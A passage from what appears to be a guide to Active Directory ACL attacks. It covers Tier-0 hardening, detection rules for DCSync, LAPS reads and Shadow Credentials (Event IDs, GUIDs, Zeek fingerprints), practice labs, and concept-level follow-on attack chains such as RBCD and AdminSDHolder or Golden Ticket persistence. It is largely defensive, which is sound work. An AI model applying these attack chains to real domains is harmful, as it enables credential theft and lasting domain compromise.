  - Principals holding Owner, GenericAll, WriteDACL on each Tier-0 User/Computer
- Use BloodHound CE's **"Early Warning" alert** feature

### 11.3 Protected groups (`adminCount=1`)

- Apply the **Protected Users** group to all of Tier-0 — blocks NTLM/RC4, shortens TGT
  lifetime, forbids delegation
- **Review every member** of the Account Operators / Backup Operators / Server Operators /
  Print Operators groups — historically excessive rights are bundled in them

### 11.4 LAPS access restriction

- Adopt new LAPS + enable `msLAPS-EncryptedPassword` (encryption)
- If legacy `ms-Mcs-AdmPwd` remains, **delete it or apply a Deny ACE**
- Read ACEs only for **a Help Desk subset** or the PAM system's own service account

### 11.5 GPO change auditing

- **Alert within 4 minutes** on changes to `Default Domain Policy` / `Default Domain Controllers Policy`
- Cross-check every GPO change against **CMDB/ITSM tickets**
- **Keep membership minimal** in the GPO creation right (Group Policy Creator Owners)

### 11.6 Just-in-Time management

- Principle of **zero everyday members** in the Domain Admins group
- **Request → approval → time-limited membership** flow via JIT (e.g., PAM, Entra PIM,
  Azure AD Privileged Identity Management)
- Apply Protected Users even during JIT

### 11.7 AdminSDHolder monitoring

- Assuming SDProp's **default 60 minutes**, combine **5136 + 4780** alerts to also catch
  **short anomalous changes under 60 minutes**
- **Immediate alert + automatic rollback** for ACL changes on the AdminSDHolder object
  itself

### 11.8 Checklist

- [ ] Replicating Directory Changes/All exists on no one outside DA/EA/DC
- [ ] no abnormal Principal holds WriteDACL/GenericAll in the AdminSDHolder ACL
- [ ] `ms-DS-MachineAccountQuota = 0`
- [ ] all of Tier-0 registered in the Protected Users group
- [ ] LAPS password read ACEs reduced to the operations group
- [ ] gMSA `msDS-GroupMSAMembership` limited to only the hosts that need it
- [ ] GPO change audit rules enabled
- [ ] DCs isolated in a Tier-0 network segment

- Sources: [Microsoft — Enterprise Access Model](https://learn.microsoft.com/en-us/security/privileged-access-workstations/privileged-access-access-model), [Microsoft — Privileged Access Workstations](https://learn.microsoft.com/en-us/security/privileged-access-workstations/privileged-access-devices), [Microsoft — Protected Users group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group), [Microsoft — Securing Privileged Access](https://learn.microsoft.com/en-us/security/privileged-access-workstations/)

---

## 12. Detection — log IDs, Zeek, BloodHound CE automation

### 12.1 Key Event IDs

| Event ID | Source | Meaning |
|---|---|---|
| **4662** | Security (DC) | AD object access/change. The GUID in the `Properties` field identifies **DCSync, LAPS reads, gMSA reads, KeyCredentialLink writes** |
| **5136** | Security (DC) | directory object change — ACL change, attribute change |
| **4780** | Security (DC) | SDProp resets protected group ACLs — indirect signal of AdminSDHolder change |
| **4720** | Security (DC) | **user account creation** — also watch machine account creation including addcomputer |
| **4732 / 4728** | Security (DC) | member added to a local/global group — AddMember attack signal |
| **4738** | Security (DC) | user account change — UAC flag change signal |
| **4769** | Security (DC) | TGS issuance — connects to the Kerberos chain |
| **4624 / 4625** | Security (all hosts) | logon success/failure — tracks WMI/SMB logins after LAPS acquisition |

### 12.2 Key GUIDs in 4662

| GUID | Meaning |
|---|---|
| `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` | DS-Replication-Get-Changes |
| `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` | DS-Replication-Get-Changes-All → the **DCSync** core |
| `89e95b76-444d-4c62-991a-0facbeda640c` | DS-Replication-Get-Changes-In-Filtered-Set |
| `5b47d60f-6090-40b2-9f37-2a4de88f3063` | msDS-KeyCredentialLink → **Shadow Credentials** |
| `00299570-246d-11d0-a768-00aa006e0529` | User-Force-Change-Password |
| `bf967a7e-0de6-11d0-a285-00aa003049e2` | ms-Mcs-AdmPwd (legacy LAPS) |

### 12.3 Zeek LDAP logs

Zeek's LDAP analyzer (2023+) logs **ldapsearch-based collection** (ldapdomaindump,
bloodhound-python). Abnormally large **`baseObject` + `subtree` searches**, especially
queries like `(objectClass=*)` and `(samAccountType=805306368)`, are typical fingerprints
of BloodHound collection.

### 12.4 BloodHound CE attack path auto-alerts

BloodHound CE **re-evaluates daily** the **"User has Domain Admin within X hops"**
condition in its **"Attack Paths"** feature. When a newly appearing path shows up, it
auto-publishes an alert/ticket. This is one of the highest-value features, and the
operations side manages **"path count reduction rate"** as a KPI.

### 12.5 Correlation analysis examples

- **4720 (user created)** + **5136 (msDS-AllowedToActOnBehalfOfOtherIdentity
  write)** from the **same Principal** within minutes → RBCD attack pattern
- **4662 (DCSync GUID)** from a **Non-DC Principal** → immediate alert
- **4738 + UAC change (0x400000 or 0x80000)** → AS-REP-capable toggle or Unconstrained
  toggle — attack pre-preparation signal

- Sources: [Microsoft — Audit Directory Service Access](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/audit-directory-service-access), [Zeek LDAP](https://docs.zeek.org/en/current/scripts/base/protocols/ldap/), [SpecterOps — BloodHound CE Attack Paths](https://support.bloodhoundenterprise.io/hc/en-us/articles/16124484138651)

---

## 13. Lab environments (public labs)

| Environment | Techniques covered | Official docs |
|---|---|---|
| [GOAD — North.sevenkingdoms / Essos / full edition](https://github.com/Orange-Cyberdefense/GOAD) | ACL chains, LAPS, DCSync, GPO abuse, Trust | GOAD README |
| [GOAD-Light](https://github.com/Orange-Cyberdefense/GOAD) | reduced edition, basic ACL + DCSync | same |
| [HTB — Forest (retired)](https://www.hackthebox.com/machines/Forest) | AS-REP Roast → Exchange ACL → DCSync | HTB official Writeups |
| [HTB — Cascade (retired)](https://www.hackthebox.com/machines/Cascade) | DPAPI decryption → LAPS chain | same |
| [HTB — Blackfield (retired)](https://www.hackthebox.com/machines/Blackfield) | AS-REP + ForceChangePassword + LSA backup + DCSync | same |
| [HTB — Return (retired)](https://www.hackthebox.com/machines/Return) | tamper with the LDAP setting via the web UI → collect plaintext credentials → service chain | same |
| [HTB — Support (retired)](https://www.hackthebox.com/machines/Support) | LDAP password extraction → GenericAll on Computer → RBCD | same |
| [HTB — Monteverde (retired)](https://www.hackthebox.com/machines/Monteverde) | Azure AD Connect service account → DCSync | same |
| [HTB — Certified (retired)](https://www.hackthebox.com/machines/Certified) | WriteOwner → GenericAll → Shadow Credentials → AD CS | same |
| [HTB — Intelligence (retired)](https://www.hackthebox.com/machines/Intelligence) | DNS records + gMSA | same |

ACL attacks **necessarily include changes that leave traces**, so even in a lab, record
every command, ACE, group membership, and password change, and restore them before the
engagement ends. For restore commands like `dacledit -action remove`,
`owneredit -action write -new-owner <original>`, `Remove-DomainGroupMember`, and others,
**verify all the way through to a success response**.

---

## 14. Attacks leading to the next step

- **Into the authentication domain**: `AddKeyCredentialLink` obtained via ACL → Shadow
  Credentials → PKINIT → NT hash. For details, see
  [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|Advanced AD — A Complete Guide to AD CS Certificate Attacks]] §4 and
  [[Advanced AD - A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks|Advanced AD — A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks]]
  §5. The three-stage linkage of **"ACL → certificate → ticket"** is typical.
- **Combine with relay**: if you can write `msDS-AllowedToActOnBehalfOfOtherIdentity` on a machine object via ACL, you can reuse the machine account
  authentication collected in [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]]
  as an RBCD target.
- **Persistence**: the DCSync + Golden Ticket combination is **permanent persistence
  until krbtgt is reset twice**. In addition, **AdminSDHolder ACL ACEs** and
  **Shadow Credentials** become backdoors that allow re-entry **even without group
  membership**. Defenders must keep in mind that **removing one type of persistence is
  not a reason to relax**.
- **Forest boundary**: cross-domain ACLs within the same Forest (writes by Enterprise
  Admins, Schema Admins) affect the entire Forest. The principle that **the security
  boundary is the Forest** also holds in the ACL domain. For the detailed Forest/Trust
  structure, see [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]].
- **Intersection with Entra ID**: DCSync rights are automatically granted to the Azure AD
  Connect service account at install time. If that account is leaked, the impact spreads
  to the Entra ID side as well in hybrid environments. Hybrid attacks are covered in a
  separate post.

---

- Source collection: [SpecterOps — BloodHound CE docs](https://support.bloodhoundenterprise.io/), [BloodHoundAD/BloodHound-Legacy](https://github.com/BloodHoundAD/BloodHound), [harmj0y — ACE design](https://posts.specterops.io/an-ace-up-the-sleeve-designing-active-directory-dacl-backdoors-5c7fd3f7f38), [dirkjanm — AD deep-dive blog](https://dirkjanm.io/), [fortra/impacket secretsdump/dacledit/owneredit](https://github.com/fortra/impacket), [Microsoft — Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), [Microsoft — gMSA](https://learn.microsoft.com/en-us/windows-server/security/group-managed-service-accounts/group-managed-service-accounts-overview), [Microsoft — AdminSDHolder](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory), [Hackndo/pyGPOAbuse](https://github.com/Hackndo/pyGPOAbuse), [FSecureLABS/SharpGPOAbuse](https://github.com/FSecureLABS/SharpGPOAbuse), [Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec), [Orange Cyberdefense GOAD](https://github.com/Orange-Cyberdefense/GOAD)